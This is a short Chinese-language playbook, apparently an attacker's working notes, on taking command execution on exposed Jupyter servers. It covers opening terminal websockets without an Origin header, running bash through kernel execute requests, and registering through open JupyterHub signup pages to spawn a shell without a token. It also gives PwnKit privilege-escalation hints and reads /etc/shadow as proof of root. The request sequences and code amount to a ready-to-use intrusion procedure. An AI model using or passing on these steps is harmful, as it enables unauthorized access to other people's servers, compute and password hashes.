# 真 Jupyter 之后：三条拿权路

三条通道按「能否拿到命令回显」排序，实测 2026-11。

---

## 1. terminal WS（最稳，kernel WS 挂了它还在）

```http
POST /api/terminals          -> 200 {"name":"3","last_activity":"..."}
WS   /terminals/websocket/3
```

帧格式是 JSON 数组：

```python
ws.send(json.dumps(["stdin", "id; hostname\r"]))
# 回帧: ["setup",{}] / ["stdout","jovyan@...:~$ "] / ["stdout","uid=0(root)..."]
```

要点：
- 必须 `suppress_origin=True`（不带 Origin 头），带 Origin 会被 Tornado 403
- 命令结尾必须 `\r`
- 读到不再有帧就收尾，不要等固定 sleep
- 打完 `DELETE /api/terminals/<name>` 收尾

## 2. kernel WS（可执行 Python，更适合取证）

```
POST /api/kernels  -> {"id": ...}
WS   /api/kernels/<id>/channels?session_id=<uuid>
```

发送 `execute_request`，代码里用 `subprocess.run(['bash','-c',cmd])` 并 `print('OUT>>'+stdout)`，
然后在 `stream` 消息里收输出。

坑：
- 同一台反复建 kernel 会堆积，收尾 `DELETE /api/kernels/<id>`
- kernel 未 idle 就发 execute 会丢，先读 `status` 帧或 sleep 2–3s
- 盘满的机器（`df` 100%）会让 kernel 建不出来，表现为 500/超时 —— 换个通道用 terminal

## 3. JupyterHub 开放注册（无 token 也能拿 shell）

```http
GET  /hub/signup        -> 有表单 = 开放注册
POST /hub/signup        -> username / pw 或 password 或 signup_password+confirmation（字段名逐站不同，先 GET 读表单）
POST /hub/login         -> _xsrf 必须取自 /hub/login 页面，不要复用 signup 页的
GET  /hub/spawn         -> 起单用户 server
GET  /user/<name>/api/status -> 200 带 last_activity = server 起来了
```

单用户 server 的 kernel 创建要带 CSRF：

```python
s.get(f"{base}/tree")                       # 拿 _xsrf cookie
s.post(f"{base}/api/kernels", json={}, headers={"X-XSRFToken": xsrf})
```

WS 走 `wss://host/user/<name>/api/kernels/<kid>/channels`，header 带整串 Cookie。

实测身份：`uid=1155(jupyter-pr180296)`，不是 root —— 这类 hub 多为多用户学习机，
单用户 server 以普通用户跑。要 root 得另找提权面（先看 `pkexec` 版本，Ubuntu 18.04 的
`0.105-20ubuntu0.18.04.6` 已打 PwnKit 补丁，别浪费时间）。

## 4. 身份判据

```bash
id; hostname; uname -r; head -1 /etc/shadow; nvidia-smi -L
```

`head -1 /etc/shadow` 是 root 的硬证据（能读 hash 行）。读到就是 root，读不到就是普通用户。
